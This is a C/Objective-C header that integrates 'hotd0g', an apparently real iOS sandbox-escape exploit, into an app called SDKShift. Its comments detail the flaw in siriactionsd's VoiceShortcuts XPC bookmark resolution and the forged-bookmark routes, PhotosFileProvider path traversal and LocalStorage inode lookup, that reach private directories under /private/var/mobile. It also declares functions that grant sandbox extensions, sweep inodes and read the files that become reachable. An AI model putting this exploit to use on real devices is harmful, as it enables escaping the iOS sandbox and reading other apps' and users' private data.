//
//  hotd0g.h
//  SDKShift for Duo
//
//  Integration of hotd0g into the SDKShift sandbox-escape layer.
//  The original hotd0g proof of concept is:
//
//      hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
//      Copyright (C) 2026 Simon Münch (lostfnm)
//
//      This program is free software: you can redistribute it and/or modify
//      it under the terms of the GNU General Public License as published by
//      the Free Software Foundation, either version 3 of the License, or
//      (at your option) any later version.
//
//      This program is distributed in the hope that it will be useful,
//      but WITHOUT ANY WARRANTY; without even the implied warranty of
//      MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
//      GNU General Public License for more details.
//
//      You should have received a copy of the GNU General Public License
//      along with this program.  If not, see <https://www.gnu.org/licenses/>.
//
//  This file keeps the original copyright and license notices above.
//
//  hotd0g reaches the file system through `siriactionsd`'s VoiceShortcuts XPC
//  interface: `-[VCVoiceShortcutManagerAccessWrapper resolveBookmarkData:completion:]`
//  is missing the `allowFileBookmarksAccess` gate and the bookmark's FileProvider
//  identifier HMAC is not validated. Swapping the provider to PhotosFileProvider
//  (relative path traversal) or LocalStorage (`fid=<inode>`) widens reach to
//  /private/var/mobile/Containers, /private/var/mobile/Media and
//  /private/var/mobile/Library.
//
//  Unlike worse_query, hotd0g does not need an App Group entitlement.
//

#ifndef hotd0g_h
#define hotd0g_h

#import <Foundation/Foundation.h>

/// Receives one human-readable line per hotd0g step. Optional; may be nil.
void hd_set_logger(void (^ _Nullable log)(NSString * _Nonnull line));

/// Force Duo modification (GPL-3.0 §5a), ported for SDKShift: when YES, FPCarrier
/// bookmarks a hidden file in this app's own Documents instead of an iCloud Drive
/// item. A device without iCloud Drive has no iCloud carrier, and hotd0g then
/// needs this local carrier to work at all.
extern BOOL hd_force_local_carrier;
/// Human-readable name of the carrier the last FPCarrier build landed on.
extern NSString * _Nonnull hd_carrier_source;

/// Connects to com.apple.siri.VoiceShortcuts.xpc and checks the harness control
/// (getVoiceShortcutsWithCompletion:). Returns @{ ok, control, shortcutCount, ... }.
NSDictionary<NSString *, id> * _Nonnull hd_connect(void);

/// Original bug route: resolve a caller-built bookmark for `path` through
/// siriactionsd and consume the returned sandbox extension.
/// Returns @{ ok, resolvedPath, tokenClass, tokenBytes, handle, ... }.
NSDictionary<NSString *, id> * _Nonnull hd_grant(NSString * _Nonnull path);

/// PhotosFileProvider route: forge a bookmark whose item climbs out of the
/// provider tree into /private/var/mobile/Containers or /private/var/mobile/Media.
/// Returns @{ ok, url, tokenClass, tokenBytes, ... }.
NSDictionary<NSString *, id> * _Nonnull hd_photos_grant(NSString * _Nonnull path);

/// LocalStorage route: grant a path by inode through the `fid=<inode>` item
/// namespace. Use for /private/var/mobile/Library targets.
/// Returns @{ ok, path, ino, resolved, tokenClass, tokenBytes, writable, entries, ... }.
NSDictionary<NSString *, id> * _Nonnull hd_fid_grant(NSString * _Nonnull path);

/// Enumerates reachable inodes from 1..maxInodes with fsgetpath, grouped by area.
/// Used to name /private/var/mobile/Library paths the sandbox hides.
/// Returns @{ tried, resolved, hidden, elapsed, categories, paths }.
NSDictionary<NSString *, id> * _Nonnull hd_inode_sweep(unsigned long long maxInodes, double seconds);

/// Read-only filesystem helpers used to report and prove reach.
NSDictionary<NSString *, id> * _Nonnull hd_status(NSString * _Nonnull path);
NSDictionary<NSString *, id> * _Nonnull hd_list(NSString * _Nonnull path);
NSDictionary<NSString *, id> * _Nonnull hd_read(NSString * _Nonnull path, unsigned long long offset, unsigned long long maxBytes);
NSDictionary<NSString *, id> * _Nonnull hd_identity(void);

#endif /* hotd0g_h */
